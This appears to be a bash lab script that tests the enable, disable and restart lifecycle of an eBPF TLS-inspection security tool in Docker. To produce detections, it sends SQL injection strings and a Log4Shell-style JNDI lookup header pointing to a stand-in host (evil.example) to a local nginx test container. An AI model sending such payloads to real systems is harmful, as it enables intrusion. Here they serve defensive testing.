#!/bin/bash
# Supervisor lifecycle in the lab (inside WSL): enable -> helper child starts -> findings in the shadow file -> disable -> helper ends;
# then kill -9 of the helper child -> restart policy. usage: tls-sup.sh [image]
IMG=${1:-spike-nginx-u24}
BIN=${BIN:-/t/release/tyrosecd}
docker rm -f tn-sup tlsa >/dev/null 2>&1
docker network inspect tls-net >/dev/null 2>&1 || docker network create tls-net >/dev/null
docker run -d --name tn-sup --network tls-net --network-alias web $IMG >/dev/null
docker run -d --name tlsa --privileged --pid=host -e TYROSD_TLS_POLL_SECS=3 -v /sys/kernel/btf:/sys/kernel/btf:ro -v tyrosd-tls-target:/t:ro ebpf-spike-dev sleep 600 >/dev/null
sleep 2
X="docker exec tlsa"
$X mkdir -p /var/lib/tyrosecd
echo "--- 1. switch is OFF by default; enable needs a probe result and --yes"
$X $BIN tls enable 2>&1 | tail -2
$X $BIN ebpf probe 2>&1 | grep -E '"level"|"reason"'
$X $BIN tls enable 2>&1 | tail -2
echo "--- 2. enable with --yes"
$X $BIN tls enable --yes 2>&1 | tail -1
docker exec -d tlsa sh -c "TYROSD_TLS_POLL_SECS=3 $BIN tls supervise > /tmp/sup.log 2>&1"
sleep 8
$X $BIN tls status 2>&1 | grep -E '"mode"|"running"|"blocked"' | head -4
CL="docker run --rm --network tls-net spike-client"
$CL bash -c 'curl -sk --http1.1 -X POST -d "q=1 union select 1,2,3-- -" https://web/post -o /dev/null; curl -sk -H "X-Api: \${jndi:ldap://evil.example/a}" https://web/ -o /dev/null; curl -sk --http2 -X POST -d "id=1 union select 9,9" https://web/p2 -o /dev/null'
sleep 4
echo "--- 3. shadow file (redacted findings only):"
$X $BIN tls shadow 2>&1 | cut -c1-260
$X sh -c 'ls -l /var/lib/tyrosecd/ | grep tls; stat -c "%a %n" /var/lib/tyrosecd/tls-shadow.jsonl'
echo "--- 4. helper process / probes while on:"
$X sh -c 'pgrep -f "^/t/release/tyrosecd tls helper" | head -2; bpftool prog show 2>/dev/null | grep -c tyrosec_'
echo "--- 5. disable -> helper must end"
$X $BIN tls disable | head -1
sleep 7
$X sh -c 'pgrep -f "^/t/release/tyrosecd tls helper" | wc -l; bpftool prog show 2>/dev/null | grep -c tyrosec_'
$X $BIN tls status 2>&1 | grep -E '"mode"|"running"|why' | head -4
echo "--- 6. enable again, kill -9 the helper child: restart policy (pause 15 min after the first stop)"
$X $BIN tls enable --yes 2>&1 | tail -1
sleep 7
$X sh -c 'kill -9 $(pgrep -f "^/t/release/tyrosecd tls helper" | head -1)'
sleep 6
$X $BIN tls status 2>&1 | grep -E '"blocked"|"why"|"running"' | head -4
$X sh -c 'cat /var/lib/tyrosecd/tls-backoff.json; echo; bpftool prog show 2>/dev/null | grep -c tyrosec_'
echo "--- nginx still answers:"; $CL curl -sk -o /dev/null -w "%{http_code}\n" https://web/
docker rm -f tn-sup tlsa >/dev/null 2>&1
